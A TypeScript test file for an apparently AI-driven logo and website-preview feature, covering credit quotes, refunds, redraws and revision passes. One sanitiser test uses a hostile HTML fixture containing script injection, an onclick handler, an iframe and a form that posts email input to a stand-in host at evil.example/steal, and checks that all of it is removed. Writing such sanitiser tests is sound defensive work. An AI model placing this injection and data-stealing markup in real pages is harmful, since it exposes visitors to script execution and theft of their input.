    const BADGE = `<svg viewBox="0 0 300 100"><circle cx="50" cy="50" r="45" fill="#c2410c"/><text id="name" x="50" y="55" font-size="12">Bean</text></svg>`;
    const calls: WorkRequest[] = [];
    const badgeFirst = (onRedraw: string | null) => fake(async (r) => { calls.push(r); return { outcome: "answered", title: "Bean mark", body: "A mark.", svg: r.redraw ? onRedraw : BADGE, meta: META, sources: [] }; });
    setEngineForTests(badgeFirst(BRAND));
    const s = await setUp();
    const w = await settled(workIdOf(await ask({ planId: s.id, seq: 1 }, { actor: s.actor })));
    expect(calls.map((c) => !!c.redraw)).toEqual([false, true]);
    expect((calls[1]!.redraw as { body: string }).body).toContain("failed the 32 px check: words sit inside a shape");
    expect(w).toMatchObject({ state: "done" });
    expect(w.svg).toContain('x="40"');
    expect((await s.ledger()).map((l) => l.delta)).toEqual([-25]);
    calls.length = 0; setEngineForTests(badgeFirst(null));
    const t = await setUp();
    const kept = await settled(workIdOf(await ask({ planId: t.id, seq: 1 }, { actor: t.actor })));
    expect(kept).toMatchObject({ state: "done" });
    expect(kept.svg).toContain('r="45"');
  });

  it("checks for free and names the price before anything is spent; Confirm spends it once; a no is said and costs nothing (user decision 2026-11-08)", async () => {
    setEngineForTests(ok);
    const s = await setUp([row(1, { title: "Logo for the cafe", by: "ai", ai: { can: true, kind: "logo concept", what: "A logo concept" } }), row(2, { title: "Short launch note", fieldId: "GR", by: "ai", ai: { can: true, kind: "copy", what: "A launch note" } })]);
    const q = await quoteAiWork({ planId: s.id, seq: 1 }, { actor: s.actor });
    expect(q).toMatchObject({ ok: true, says: expect.stringMatching(/^Pantara AI can make: A logo concept: colour and black-and-white SVG.* · 25 credits\.$/), shows: { state: "quoted", size: "large", credits: 25 } });
    expect(await s.ledger()).toEqual([]);
    const quoteId = (q as { shows: { quoteId: string } }).shows.quoteId;
    expect(await runAiWork({ quoteId }, { actor: s.actor })).toMatchObject({ ok: true, shows: { state: "running", credits: 25 } });
    expect(await runAiWork({ quoteId }, { actor: s.actor })).toMatchObject({ ok: true, shows: { credits: 0 } });
    await settled(quoteId);
    const small = await quoteAiWork({ planId: s.id, seq: 2 }, { actor: s.actor });
    expect(small).toMatchObject({ ok: true, shows: { size: "small", credits: 5 } });
    // a stale quote is asked again, never charged at its old price
    const smallId = (small as { shows: { quoteId: string } }).shows.quoteId;
    await db().updateTable("studio_ai_works").set({ created_at: new Date(Date.now() - 2 * 3600_000) }).where("id", "=", smallId).execute();
    expect(await runAiWork({ quoteId: smallId }, { actor: s.actor })).toMatchObject({ ok: false, code: "stale" });
    setEngineForTests({ ...ok, async scopeWork() { return { can: false, delivers: "", size: "small", why: "A real photo shoot needs a photographer." }; } });
    expect(await quoteAiWork({ planId: s.id, seq: 2 }, { actor: s.actor })).toMatchObject({ ok: false, code: "ai-cannot", says: "A real photo shoot needs a photographer. Nothing was charged." });
    expect((await s.ledger()).map((l) => [l.delta, l.reason])).toEqual([[-25, "spend:ai_work"]]);
  });

  it("makes a website preview beside a market row: sanitised, with the brand's logo, and refunds when no page comes out (user decision 2026-11-08)", async () => {
    const page = `<!doctype html><html><head><style>.page{display:none}.page:target{display:block}body{background:url(https://evil.example/x.png)}</style><script>alert(1)</script></head><body><nav><a href="#home">Home</a><a href="https://evil.example">Out</a></nav><section id="home" class="page" onclick="alert(2)"><img src="{{logo}}" alt="logo"><h1>Nemo Shoes</h1><iframe src="https://evil.example"></iframe><form action="https://evil.example/steal"><input type="text" name="email"><button type="submit">Join</button></form></section></body></html>`;
    const calls: WorkRequest[] = [];
    setEngineForTests(fake(async (r) => { calls.push(r); return r.site ? { outcome: "answered", title: "Shop preview", body: "## Pages\nHome.", svg: null, html: page, sources: [] } : { outcome: "answered", title: "Nemo mark", body: "## The idea\nShoes.", svg: BRAND, meta: META, sources: [] }; }));
    const s = await setUp([row(1, { title: "Logo for Nemo Shoes", by: "ai", ai: { can: true, kind: "logo concept", what: "A logo" } }), row(2, { title: "Online shop website", fieldId: "FE", ai: { can: true, kind: "website preview", what: "A clickable preview" } })]);
    await db().updateTable("companies").set({ plan: "house" }).where("id", "=", s.co.id).execute(); // three pieces of work: more than Free's 50 once (Plans p1)
    await settled(workIdOf(await ask({ planId: s.id, seq: 1 }, { actor: s.actor })));
    const w = await settled(workIdOf(await ask({ planId: s.id, seq: 2 }, { actor: s.actor }))); // set to the market, and still previewed
    expect(calls.at(-1)).toMatchObject({ site: true, visual: false });
    expect(w).toMatchObject({ state: "done", kind: "site", svg: null });
    expect(w.html).toContain("Content-Security-Policy");
    expect(w.html).toContain('<a href="#home">Home</a>');
    expect(w.html).toContain(`src="${LOGO_SLOT}"`); // the logo is filled when served (owner 2026-12-03)
    expect(w.html).not.toMatch(/<script|alert|onclick|<iframe|evil\.example/);
    expect(w.html).toContain('<form action="#">');
    setEngineForTests(fake(async (r) => ({ outcome: "answered", title: "Shop preview", body: "## Pages\nHome.", svg: null, html: r.redraw ? "<script>alert(1)</script>" : null, sources: [] })));
    const f = await settled(workIdOf(await ask({ planId: s.id, seq: 2, redo: true }, { actor: s.actor })));
    expect(f).toMatchObject({ state: "failed", error: expect.stringMatching(/^The preview didn't come out; your credits are back/) });
    const ledger = (await s.ledger()).map((l) => l.delta);
    expect(ledger.reduce((a, b) => a + b, 0)).toBe(-50); // the logo and the first preview; the failed one came back
  });

  it("a site for a business with physical things and under two photo slots is asked once more for them, and keeps them (owner 2026-12-03)", async () => {
    // @spec owner 2026-12-03 · a car showroom drawn in CSS: real photographs of each car
    const calls: WorkRequest[] = [];
    const flat = "<section><h1>Velo Motors</h1><div class=\"car\"></div></section>";
    const shot = (w: string) => `<figure class="k-shot"><img src="{{photo: ${w}}}" alt="${w}"></figure>`;
    setEngineForTests(fake(async (r) => { calls.push(r); return { outcome: "answered", title: "Site", body: "## Pages", svg: null, html: r.change ? `<section><h1>Velo Motors</h1>${shot("the coupe outside")}${shot("the coupe's cabin")}</section>` : flat, sources: [] }; }));
    const s = await setUp([row(1, { title: "Luxury car showroom website", by: "ai", ai: { can: true, kind: "website", what: "A one-page site" } })]);
    const w = await settled(workIdOf(await ask({ planId: s.id, seq: 1 }, { actor: s.actor })));
    expect(calls).toHaveLength(2);
    expect(calls[1]!.change).toMatchObject({ ask: expect.stringContaining("Add photograph slots"), size: "big", html: flat });
    expect(w.state).toBe("done");
    expect(w.html!.match(/class="k-ph"/g)).toHaveLength(2); // no picture model here: each slot is a brand plane
    calls.length = 0;
    setEngineForTests(fake(async (r) => { calls.push(r); return { outcome: "answered", title: "Site", body: "## Pages", svg: null, html: flat, sources: [] }; }));
    const s2 = await setUp([row(1, { title: "Payroll software website", by: "ai", ai: { can: true, kind: "website", what: "A one-page site" } })]);
    await db().updateTable("studio_plans").set({ objective: "Launch payroll software for accountants" }).where("id", "=", s2.id).execute();
    await settled(workIdOf(await ask({ planId: s2.id, seq: 1 }, { actor: s2.actor })));
    expect(calls).toHaveLength(1); // nothing physical: never asked
  });

  it("a new website is revised once against the art director's checklist and keeps the revision; a short or empty revision is dropped (QA 2026-12-03)", async () => {
    // @spec live Studio QA 2026-12-03 · eight reviewer rounds: half-empty rows, no photo band, a thin footer
    vi.stubEnv("SITE_POLISH", "on"); _resetEnvForTests();
    const calls: WorkRequest[] = [];
    const page = `<section><h1>Software for accountants</h1><p>${"Payroll that closes the month. ".repeat(8)}</p></section>`;
    setEngineForTests(fake(async (r) => { calls.push(r); return { outcome: "answered", title: "Site", body: "## Pages", svg: null, html: r.change ? `${page}<footer><p>Home · Contact</p></footer>` : page, sources: [] }; }));
    const s = await setUp([row(1, { title: "Payroll software website", by: "ai", ai: { can: true, kind: "website", what: "A one-page site" } })]);
    await db().updateTable("studio_plans").set({ objective: "Launch payroll software for accountants" }).where("id", "=", s.id).execute();
    const w = await settled(workIdOf(await ask({ planId: s.id, seq: 1 }, { actor: s.actor })));
    expect(calls).toHaveLength(2);
    expect(calls[1]!.change).toMatchObject({ ask: expect.stringContaining("senior art director"), size: "big", html: page });
    expect(w.html).toContain("Home · Contact");
    calls.length = 0;
    setEngineForTests(fake(async (r) => { calls.push(r); return { outcome: "answered", title: "Site", body: "## Pages", svg: null, html: r.change ? "<p>x</p>" : page, sources: [] }; }));
    const s2 = await setUp([row(1, { title: "Payroll software website", by: "ai", ai: { can: true, kind: "website", what: "A one-page site" } })]);
    await db().updateTable("studio_plans").set({ objective: "Launch payroll software for accountants" }).where("id", "=", s2.id).execute();
    const w2 = await settled(workIdOf(await ask({ planId: s2.id, seq: 1 }, { actor: s2.actor })));
    expect(calls).toHaveLength(2);
    expect(w2.html).toContain("Payroll that closes the month.");
    vi.unstubAllEnvs(); _resetEnvForTests();
  });

  it("with SITE_POLISH=vision a new website skips the blind pass and is fixed by edits from its screenshots; with no screenshots the blind pass stays (ADR-027)", async () => {
    // @spec ADR-027 · screenshot critique after photographs, edit-based fixes
    vi.stubEnv("SITE_POLISH", "vision"); _resetEnvForTests();
    const calls: WorkRequest[] = [];
    const page = `<style>.plans{display:flex}</style><section id="plans"><h1>Software for accountants</h1><p>${"Payroll that closes the month. ".repeat(8)}</p></section>`;
    setEngineForTests(fake(async (r) => { calls.push(r); return { outcome: "answered", title: "Site", body: "## Pages", svg: null, html: page, sources: [] }; }));
    const said = [{ fixes: [{ section: "#plans", viewport: "desktop", check: 3, severity: "high", see: "cards uneven", do: "use a grid" }] }, { edits: [{ find: ".plans{display:flex}", replace: ".plans{display:grid}" }] }];
    vi.stubGlobal("fetch", vi.fn(async () => new Response(JSON.stringify({ content: [{ type: "text", text: JSON.stringify(said.shift()) }], usage: { input_tokens: 10, output_tokens: 5 } }))));
    const taken: string[] = [];
    setShotsForTests({ name: "fake", async take(html) { taken.push(html); return { shots: [{ viewport: "desktop", at: 0, png: Buffer.from("x") }], facts: {} }; } });
    const s = await setUp([row(1, { title: "Payroll software website", by: "ai", ai: { can: true, kind: "website", what: "A one-page site" } })]);
    await db().updateTable("studio_plans").set({ objective: "Launch payroll software for accountants" }).where("id", "=", s.id).execute();
    const w = await settled(workIdOf(await ask({ planId: s.id, seq: 1 }, { actor: s.actor })));
    expect(calls).toHaveLength(1); // no blind pass
    expect(taken).toHaveLength(2); // the page, then the edited page re-checked for sideways scroll
    expect(w.html).toContain(".plans{display:grid}");
    expect(w.html).toContain("/*k:v1*/");
    calls.length = 0;
    setShotsForTests(null);
    const s2 = await setUp([row(1, { title: "Payroll software website", by: "ai", ai: { can: true, kind: "website", what: "A one-page site" } })]);
    await db().updateTable("studio_plans").set({ objective: "Launch payroll software for accountants" }).where("id", "=", s2.id).execute();
    await settled(workIdOf(await ask({ planId: s2.id, seq: 1 }, { actor: s2.actor })));
    expect(calls).toHaveLength(2); // no screenshots: the blind pass as before
    setShotsForTests(undefined); vi.unstubAllGlobals(); vi.unstubAllEnvs(); _resetEnvForTests();
  });

  it("reads the town a venture brief names for the photographs, and nothing when it names none", () => {
    expect(placeOf("What we do: a coffee roastery based in Manchester, UK.")).toBe("Manchester, UK");
    expect(placeOf("A bakery located in the heart of Bristol")).toBe("Bristol");
    expect(placeOf("A roastery based in Leeds. Our founders met at school.")).toBe("Leeds");
    expect(placeOf("A payroll tool in English for accountants")).toBeNull();
    expect(placeOf(null)).toBeNull();
  });

  it("a new website waits while the brand's logo is still being drawn, then goes on, and never waits past three minutes (owner 2026-12-03)", async () => {
    // @spec owner 2026-12-03 · a logo and a website asked for together: the site carries the logo
    const calls: WorkRequest[] = [];
    setEngineForTests(fake(async (r) => { calls.push(r); return { outcome: "answered", title: "Site", body: "## Pages", svg: null, html: `<section><h1>Mia</h1>${'<img src="{{photo: the cafe}}" alt="c">'.repeat(2)}</section>`, sources: [] }; }));
    const s = await setUp([row(1, { title: "Logo for Mia", by: "ai", ai: { can: true, kind: "logo", what: "A logo" } }), row(2, { title: "Mia website", by: "ai", ai: { can: true, kind: "website", what: "A site" } })]);
    const base = { company_id: s.co.id, person_id: s.actor.personId, plan_id: s.id, state: "running" };
    const logo = uuidv7(), site = uuidv7();
    await db().insertInto("studio_ai_works").values([{ ...base, id: logo, seq: 1, kind: "visual", title: "Logo for Mia" }, { ...base, id: site, seq: 2, kind: "site", title: "Mia website" }]).execute();
    expect(await doAiWork(site)).toMatchObject({ done: false, cursor: "logo" });
    expect(calls).toHaveLength(0);
    await db().updateTable("studio_ai_works").set({ created_at: new Date(Date.now() - LOGO_WAIT_MS - 1000) }).where("id", "=", site).execute();
    expect(await doAiWork(site)).toMatchObject({ done: true }); // waited long enough: made without it
    expect(calls).toHaveLength(1);
    const again = uuidv7();
    await db().insertInto("studio_ai_works").values({ ...base, id: again, seq: 2, kind: "site", title: "Mia website" }).execute();
    await db().updateTable("studio_ai_works").set({ state: "done", svg: LOGO }).where("id", "=", logo).execute();
    expect(await doAiWork(again)).toMatchObject({ done: true }); // the logo landed: made at once
    expect(calls).toHaveLength(2);
  });

  it("finds the way back to the person's own conversation that holds the plan, and nobody else's", async () => {
    const s = await setUp();
    expect(await threadOfPlan(s.id, s.co.id, s.actor.personId)).toBeNull();
    const other = await makePerson();
    await db().insertInto("assistant_threads").values({ id: uuidv7(), company_id: s.co.id, person_id: other.id, title: "Theirs", plan_ids: [s.id] }).execute();
    expect(await threadOfPlan(s.id, s.co.id, s.actor.personId)).toBeNull();
    const mine = uuidv7();
    await db().insertInto("assistant_threads").values({ id: mine, company_id: s.co.id, person_id: s.actor.personId, title: "Cafe launch", plan_ids: [s.id] }).execute();
    expect(await threadOfPlan(s.id, s.co.id, s.actor.personId)).toEqual({ id: mine, title: "Cafe launch" });
  });

  it("a website Pantara AI made counts as its row's work, and a failed run after it never hides it (user 2026-11-26)", async () => {
    const s = await setUp([row(1, { title: "Tea brand website", by: "ai", ai: { can: true, kind: "website", what: "A one-page site" } })]);
    const made = uuidv7(), again = uuidv7();
    const base = { company_id: s.co.id, person_id: s.actor.personId, plan_id: s.id, seq: 1, kind: "site", title: "Tea brand website" };
    await db().insertInto("studio_ai_works").values({ ...base, id: made, state: "done", html: "<p>Tea</p>", created_at: new Date(Date.now() - 60_000) }).execute();
    await db().insertInto("studio_ai_works").values({ ...base, id: again, state: "failed", error: "It did not finish." }).execute();
    expect((await aiWorksOf(s.id, s.co.id)).get(1)).toMatchObject({ id: made, state: "done" });
    expect(await resultsOf([s.id], s.co.id)).toMatchObject([{ workId: made, state: "done" }]); // the chat reads the same truth as the map
  });

  it("a row now previewed counts only its preview as its work; an older piece of another kind is left at its own address (QA 2026-11-08)", async () => {
    setEngineForTests(ok);
    const s = await setUp([row(1, { title: "Online shop website", fieldId: "FE", ai: { can: true, kind: "website preview", what: "A clickable preview" } })]);
    const old = uuidv7();
    await db().insertInto("studio_ai_works").values({ id: old, company_id: s.co.id, person_id: s.actor.personId, plan_id: s.id, seq: 1, kind: "text", title: "Nemo Shoes Brand Guide", state: "done", body: "Guide" }).execute();
    expect((await aiWorksOf(s.id, s.co.id)).has(1)).toBe(false);
    expect(await quoteAiWork({ planId: s.id, seq: 1 }, { actor: s.actor })).toMatchObject({ ok: true, shows: { state: "quoted" } });
    expect(await aiWorkById(old, s.co.id)).toMatchObject({ title: "Nemo Shoes Brand Guide" });
  });
});
